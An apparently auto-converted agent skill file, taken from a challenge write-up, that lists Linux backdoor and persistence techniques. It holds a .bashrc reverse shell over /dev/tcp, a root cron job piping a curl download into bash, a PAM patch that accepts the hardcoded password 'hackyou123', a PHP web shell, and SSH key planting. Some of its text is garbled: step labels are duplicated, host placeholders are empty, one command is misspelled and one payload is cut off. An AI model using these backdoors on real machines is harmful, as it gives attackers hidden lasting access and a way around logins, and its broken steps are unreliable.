---
id: challenge-linux-backdoors-576d7a
name: linux backdoors
description: In target machine, we need to set the right permissions of the file/directory. Otherwise we cannot connect SSH. Replace with your target.
category: pwn
triggers: [linux backdoors, general, unknown, linux, backdoors]
tools: [curl, netcat, python, file]
artifacts: [.so]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-f32dc70c3768
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# linux backdoors

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-f32dc70c3768.json` (`TECH-A5F0684A15BE5A10`)
**Source validation:** `imported`

## When to use

- linux backdoors
- general
- Unknown

## Steps

### 1. .bashrc

Add this line to /root/.bashrc or /home//.bashrc to gain access to target machine by reverse shell when the victim user logged in. Of course we need to always open netcat listener to be able to fetch incoming connection from the target.

```bash
bash -i >& /dev/tcp/{target_ip}/4444
```

### 2. .bashrc (command 2)

Add this line to /root/.bashrc or /home//.bashrc to gain access to target machine by reverse shell when the victim user logged in. Of course we need to always open netcat listener to be able to fetch incoming connection from the target.

```bash
nc -lvnp 4444
```

### 3. Cron

Add the following line to the cron file like /etc/crontab in the target machine. Replace {target_ip} with your ip address. Create a file named "shell" in local machine. Replace {target_ip} with your ip address. Now start local web server and listener in each terminal in local machine. Once the cron job downloads the “shell” file, run “bash” command to execute the “shell”. We should gain access to the target shell.

```bash
* * * * * root curl http://{target_ip}/shell | bash
```

### 4. Cron (command 2)

Add the following line to the cron file like /etc/crontab in the target machine. Replace {target_ip} with your ip address. Create a file named "shell" in local machine. Replace {target_ip} with your ip address. Now start local web server and listener in each terminal in local machine. Once the cron job downloads the “shell” file, run “bash” command to execute the “shell”. We should gain access to the target shell.

```bash
#!/bin/bash
bash -i >& /dev/tcp/{target_ip}/4444 0>&1
```

### 5. Cron (command 3)

Add the following line to the cron file like /etc/crontab in the target machine. Replace {target_ip} with your ip address. Create a file named "shell" in local machine. Replace {target_ip} with your ip address. Now start local web server and listener in each terminal in local machine. Once the cron job downloads the “shell” file, run “bash” command to execute the “shell”. We should gain access to the target shell.

```bash
# Terminal 1
# We need to start this in the directory where our 'shell' file is located.
sudo python3 -m http.server 80

# Terminal 2
nc -lvnp 4444
```

### 6. pam_unix.so

The pam_unix.so module is likely located in /usr/lib/security or /usr/lib/x86_64-linux-gnu/security directory. It automatically detects and uses shadow passwords to authenticate users. See this line in the pam_unix.so. Modify this line to as below. Whenever you login to the target system using the password “hackyou123”, you can successfully login.

```bash
...

/* verify the password of this user */
retval = _unix_verify_password(pamh, name, p, ctrl);
name = p = NULL;

...
```

### 7. pam_unix.so (command 2)

The pam_unix.so module is likely located in /usr/lib/security or /usr/lib/x86_64-linux-gnu/security directory. It automatically detects and uses shadow passwords to authenticate users. See this line in the pam_unix.so. Modify this line to as below. Whenever you login to the target system using the password “hackyou123”, you can successfully login.

```bash
...

/* verify the password of this user */
if (strcmp(p, "hackyou123") != 0) {
	retval = _unix_verify_password(pamh, name, p, ctrl);
} else {
	retval = PAM_SUCCESS;
}
name = p = NULL;

AUTH_RETURN;

...
```

### 8. 1. Create a Payload

Create a php file (e.g. shell.php) into /var/www/html. Leave the php file in /var/www/html.

```bash
" . shell_exec($_REQUEST['cmd']) . "";
	}

?>
```

### 9. 2. Reverse Shell

After that, start a listener for receiving the outcomming connection. Now access to the web page as below. Replace with your ip address. We should get a shell.

```bash
nc -lvnp 4444
```

### 10. 2. Reverse Shell (command 2)

After that, start a listener for receiving the outcomming connection. Now access to the web page as below. Replace with your ip address. We should get a shell.

```bash
http:///shell.php?cmd=bach -i >& /dev/tcp//4444 0>&1
```

### 11. 1. Generate a New SSH key

First off, run the following command to generate SSH key. It will generate two keys, private key (id_rsa) and public key (id_rsa.pub).

```bash
ssh-keygen
```

### 12. 2. Transfer Our SSH Public Key to Target System

If there is no .ssh directory in target, we need to create it. Then put our public key (id_rsa.pub) into /root/.ssh or /home//.ssh in the target machine. scp command can be used for transfering it. Replace and depending on your target.

```bash
mkdir .ssh
```

## Placeholders to review

`NULL`, `PAM_SUCCESS`, `AUTH_RETURN`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
